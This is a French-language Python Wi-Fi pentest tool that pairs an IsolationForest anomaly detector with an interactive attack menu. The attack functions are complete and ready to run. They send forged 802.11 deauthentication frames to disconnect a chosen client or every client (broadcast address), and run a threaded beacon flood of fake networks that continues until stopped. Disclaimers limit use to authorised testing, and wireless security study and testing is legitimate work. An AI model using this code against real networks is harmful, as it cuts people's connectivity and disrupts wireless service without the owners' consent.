# -*- coding: utf-8 -*-
"""
Boîte à Outils de Pentest Wi-Fi avec IA v2.0
============================================
Un script Python pour le pentest Wi-Fi qui intègre l'intelligence artificielle
pour l'analyse de paquets et des modules d'attaques à but éducatif.

Avertissement : Ce script est destiné à un usage éducatif et éthique uniquement.
Utilisez-le exclusivement sur des réseaux pour lesquels vous avez une autorisation
écrite explicite. L'utilisation non autorisée est illégale et punissable.

Dépendances :
- scapy : Pour la capture et la manipulation de paquets. (pip install scapy)
- scikit-learn : Pour les modèles de machine learning. (pip install scikit-learn)
- pandas : Pour la manipulation des données. (pip install pandas)
- tqdm : Pour la barre de progression. (pip install tqdm)

Note : Ce script doit être exécuté avec les privilèges root (sudo) pour accéder
à l'interface Wi-Fi en mode moniteur.
"""

import sys
import os
import subprocess
import logging
import time
import random
import pandas as pd
from threading import Thread
from sklearn.ensemble import IsolationForest
from tqdm import tqdm
from scapy.all import sniff, sendp, Dot11, Dot11Beacon, Dot11Elt, RadioTap, Dot11Deauth, conf

# --- Configuration Globale ---
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
conf.verb = 0
APs = {}
Clients = {}

# --- Classe pour la détection d'anomalies IA ---
class AnomalyDetector:
    def __init__(self, contamination=0.05):
        self.model = IsolationForest(contamination=contamination, random_state=42)
        self.features_df = pd.DataFrame()
        self.is_trained = False

    def add_packet_data(self, packet_list):
        self.features_df = pd.DataFrame(packet_list)
        self.features_df = self.features_df.fillna(0)

    def train_model(self):
        if len(self.features_df) > 20:
            print("\n[+] Entraînement du modèle d'IA sur les données collectées...")
            self.model.fit(self.features_df)
            self.is_trained = True
            print("[+] Modèle d'IA entraîné avec succès.")
        else:
            print("\n[-] Pas assez de données pour l'entraînement du modèle d'IA. Capturez plus de paquets.")

    def predict_anomaly(self, new_data):
        if self.is_trained:
            new_df = pd.DataFrame([new_data], columns=self.features_df.columns)
            prediction = self.model.predict(new_df.fillna(0))
            return prediction[0] == -1
        return False

# --- Fonctions de base (Gestion Interface, Scan) ---
def check_root():
    if sys.platform.startswith('linux') and os.geteuid() != 0:
        print("[-] Erreur : Ce script doit être exécuté en tant que root (avec sudo).")
        sys.exit(1)

def get_interfaces():
    interfaces = []
    try:
        for line in subprocess.check_output(['iwconfig']).decode('utf-8').split('\n'):
            if 'IEEE 802.11' in line:
                interfaces.append(line.split()[0])
    except FileNotFoundError:
        return []
    return interfaces

def set_monitor_mode(interface):
    print(f"[!] Activation du mode moniteur pour {interface}...")
    try:
        subprocess.run(["airmon-ng", "check", "kill"], check=True, capture_output=True)
        proc = subprocess.run(["airmon-ng", "start", interface], check=True, capture_output=True)
        if "monitormode" in proc.stdout.decode().lower():
            print(f"[+] Mode moniteur activé avec succès sur {interface}mon.")
            return f"{interface}mon"
        return None
    except (subprocess.CalledProcessError, FileNotFoundError):
        print(f"[-] Échec de l'activation du mode moniteur. Assurez-vous que 'aircrack-ng' est installé.")
        return None

def stop_monitor_mode(interface):
    print(f"\n[!] Désactivation du mode moniteur pour {interface}...")
    try:
        subprocess.run(["airmon-ng", "stop", interface], check=True, capture_output=True)
        print("[+] Mode moniteur désactivé.")
    except (subprocess.CalledProcessError, FileNotFoundError):
        print(f"[-] Échec de la désactivation du mode moniteur.")

def scan_networks_handler(packet):
    if packet.haslayer(Dot11Beacon):
        bssid = packet[Dot11].addr2
        ssid = packet[Dot11Elt].info.decode()
        if bssid not in APs:
            APs[bssid] = ssid
            print(f"[AP Détecté] BSSID: {bssid} - SSID: {ssid}")
    elif packet.haslayer(Dot11) and packet.type == 2 and not packet.addr1.startswith("ff:ff:ff"):
        client_mac = packet.addr2
        ap_mac = packet.addr1
        if client_mac not in Clients and ap_mac in APs:
            Clients[client_mac] = APs[ap_mac]
            print(f"  [Client Détecté] MAC: {client_mac} -> Connecté à {APs[ap_mac]} ({ap_mac})")

def scan_networks(interface):
    print(f"\n[*] Lancement du scan sur {interface}. Appuyez sur CTRL+C pour arrêter.")
    try:
        sniff(iface=interface, prn=scan_networks_handler, timeout=60)
    except Exception as e:
        print(f"Une erreur est survenue pendant le scan : {e}")
    print("\n[+] Scan terminé.")
    print(f"Total APs: {len(APs)}, Total Clients: {len(Clients)}")

# --- Fonctions d'attaques ---
def deauth_attack(interface, target, bssid, count):
    print(f"\n[!!!] ATTAQUE DE DÉSAUTHENTIFICATION [!!!]")
    print(f"    -> Cible   : {target}")
    print(f"    -> BSSID   : {bssid}")
    print(f"    -> Interface: {interface}")
    
    packet = RadioTap() / Dot11(type=0, subtype=12, addr1=target, addr2=bssid, addr3=bssid) / Dot11Deauth(reason=7)
    
    print(f"\n[*] Envoi de {count} paquets de désauthentification...")
    sendp(packet, iface=interface, count=count, inter=0.1, verbose=0)
    print("[+] Attaque terminée.")

def beacon_flood(interface, ssid_base):
    print(f"\n[!!!] ATTAQUE BEACON FLOOD [!!!]")
    print("Cette attaque va générer une multitude de faux réseaux Wi-Fi.")
    print("Appuyez sur CTRL+C pour arrêter.")
    
    # This sub-function will be the target for each thread.
    def send_beacon(ssid):
        bssid = f"00:11:22:33:{random.randint(0, 255):02x}:{random.randint(0, 255):02x}"
        beacon = Dot11Beacon(cap='ESS+privacy')
        essid = Dot11Elt(ID='SSID', info=ssid, len=len(ssid))
        frame = RadioTap() / Dot11(type=0, subtype=8, addr1='ff:ff:ff:ff:ff:ff', addr2=bssid, addr3=bssid) / beacon / essid
        
        # sendp with loop=0 will send packets indefinitely.
        # Because the threads are daemons, they will be terminated when the main program exits.
        sendp(frame, iface=interface, inter=0.1, loop=0, verbose=0)

    threads = []
    try:
        for i in range(10): # Crée 10 faux réseaux
            ssid = f"{ssid_base}_{i}"
            thread = Thread(target=send_beacon, args=(ssid,), daemon=True)
            threads.append(thread)
            thread.start()
            print(f"[+] Lancement du faux réseau : {ssid}")
        
        # Keep the main thread alive to allow daemon threads to run.
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[+] Arrêt de l'inondation de balises.")


# --- Fonctionnalité IA ---
def run_ai_detector(interface):
    detector = AnomalyDetector()
    packets_for_training = []

    def training_packet_handler(packet):
        if packet.haslayer(Dot11):
            data = {
                'packet_size': len(packet),
                'rssi': packet.dBm_AntSignal if 'dBm_AntSignal' in packet.fields else -100,
                'is_beacon': 1 if packet.subtype == 8 else 0,
                'is_probe_req': 1 if packet.subtype == 4 else 0,
                'is_deauth': 1 if packet.subtype == 12 else 0
            }
            packets_for_training.append(data)

    duration = int(input("Entrez la durée de la collecte de données pour l'entraînement (en secondes, ex: 60) : "))
    print(f"[*] Phase de collecte de données pour l'IA ({duration}s)...")
    sniff(iface=interface, prn=training_packet_handler, timeout=duration)
    
    detector.add_packet_data(packets_for_training)
    detector.train_model()

    if not detector.is_trained:
        return

    print("\n[*] Début de la détection d'anomalies en temps réel. (CTRL+C pour arrêter)")
    def anomaly_handler(packet):
        if packet.haslayer(Dot11):
            data = {
                'packet_size': len(packet),
                'rssi': packet.dBm_AntSignal if 'dBm_AntSignal' in packet.fields else -100,
                'is_beacon': 1 if packet.subtype == 8 else 0,
                'is_probe_req': 1 if packet.subtype == 4 else 0,
                'is_deauth': 1 if packet.subtype == 12 else 0
            }
            if detector.predict_anomaly(data):
                print(f" [!!!] ANOMALIE DÉTECTÉE : {packet.summary()}")

    try:
        sniff(iface=interface, prn=anomaly_handler, store=0)
    except KeyboardInterrupt:
        print("\n[+] Arrêt de la détection.")

# --- Menus Interactifs ---
def attacks_menu(interface):
    while True:
        print("\n" + "="*20 + " MENU ATTAQUES " + "="*20)
        print("   /!\\ AVERTISSEMENT /!\\")
        print("   L'utilisation de ces fonctions est illégale sans autorisation.")
        print("   Assurez-vous d'être dans un environnement contrôlé et autorisé.")
        print("="*55)
        print("1. Scanner les réseaux pour trouver des cibles")
        print("2. Attaque de Désauthentification")
        print("3. Inondation de Balises (Beacon Flood)")
        print("4. Retour au menu principal")
        choice = input("Votre choix : ")

        if choice == '1':
            scan_networks(interface)
        elif choice == '2':
            bssid = input("Entrez le BSSID du point d'accès cible : ")
            target = input("Entrez l'adresse MAC du client cible (ou 'ff:ff:ff:ff:ff:ff' pour tous) : ")
            count = int(input("Nombre de paquets à envoyer : "))
            deauth_attack(interface, target, bssid, count)
        elif choice == '3':
            ssid_base = input("Entrez un nom de base pour les faux SSID : ")
            beacon_flood(interface, ssid_base)
        elif choice == '4':
            break

def main_menu():
    check_root()
    interfaces = get_interfaces()
    if not interfaces:
        print("[-] Aucune interface Wi-Fi compatible trouvée. Assurez-vous que votre matériel est détecté.")
        return

    print("Interfaces Wi-Fi disponibles :", ", ".join(interfaces))
    interface = input("Choisissez l'interface à utiliser : ")
    if interface not in interfaces:
        print("[-] Interface invalide.")
        return

    monitor_interface = set_monitor_mode(interface)
    if not monitor_interface:
        return

    try:
        while True:
            print("\n" + "="*20 + " MENU PRINCIPAL " + "="*20)
            print(f"Interface en mode moniteur : {monitor_interface}")
            print("1. Détecteur d'anomalies avec IA")
            print("2. Menu des Attaques")
            print("3. Quitter")
            choice = input("Votre choix : ")

            if choice == '1':
                run_ai_detector(monitor_interface)
            elif choice == '2':
                attacks_menu(monitor_interface)
            elif choice == '3':
                break
    finally:
        stop_monitor_mode(monitor_interface)
        print("\n[+] Script terminé.")

if __name__ == "__main__":
    main_menu()